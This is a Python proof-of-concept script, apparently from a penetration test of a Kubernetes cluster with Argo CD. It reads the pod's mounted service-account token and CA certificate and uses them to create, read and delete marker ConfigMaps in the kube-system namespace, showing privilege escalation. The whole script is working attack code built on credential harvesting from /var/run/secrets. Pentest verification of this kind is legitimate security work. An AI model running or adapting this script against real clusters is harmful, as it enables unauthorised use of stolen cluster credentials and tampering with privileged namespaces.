import ssl, http.client, json
tok=open('/var/run/secrets/kubernetes.io/serviceaccount/token').read().strip()
ctx=ssl.create_default_context(cafile='/var/run/secrets/kubernetes.io/serviceaccount/ca.crt')
def req(method, path, body=None):
    c=http.client.HTTPSConnection('kubernetes.default.svc', 443, context=ctx, timeout=25)
    h={'Authorization':'Bearer '+tok}
    if body is not None:
        h['Content-Type']='application/json'; body=json.dumps(body)
    c.request(method, path, headers=h, body=body)
    r=c.getresponse(); b=r.read().decode('utf-8','replace'); c.close()
    return r.status, b
# verify leftover from previous run
st,b=req('GET','/api/v1/namespaces/kube-system/configmaps/pentest-write-poc')
print('GET leftover =>', st, 'marker_present=', 'argocd-admin-escalation-poc' in b)
st,b=req('DELETE','/api/v1/namespaces/kube-system/configmaps/pentest-write-poc')
print('DELETE leftover =>', st)
st,b=req('GET','/api/v1/namespaces/kube-system/configmaps/pentest-write-poc')
print('GET after delete =>', st)
# full clean cycle
cm={'apiVersion':'v1','kind':'ConfigMap','metadata':{'name':'pentest-write-poc2','namespace':'kube-system'},'data':{'marker':'argocd-admin-escalation-poc'}}
st,b=req('POST','/api/v1/namespaces/kube-system/configmaps',cm)
print('CREATE #2 =>', st)
st,b=req('GET','/api/v1/namespaces/kube-system/configmaps/pentest-write-poc2')
print('GET #2 =>', st, 'marker_present=', 'argocd-admin-escalation-poc' in b)
st,b=req('DELETE','/api/v1/namespaces/kube-system/configmaps/pentest-write-poc2')
print('DELETE #2 =>', st)
st,b=req('GET','/api/v1/namespaces/kube-system/configmaps/pentest-write-poc2')
print('GET #2 after delete =>', st)
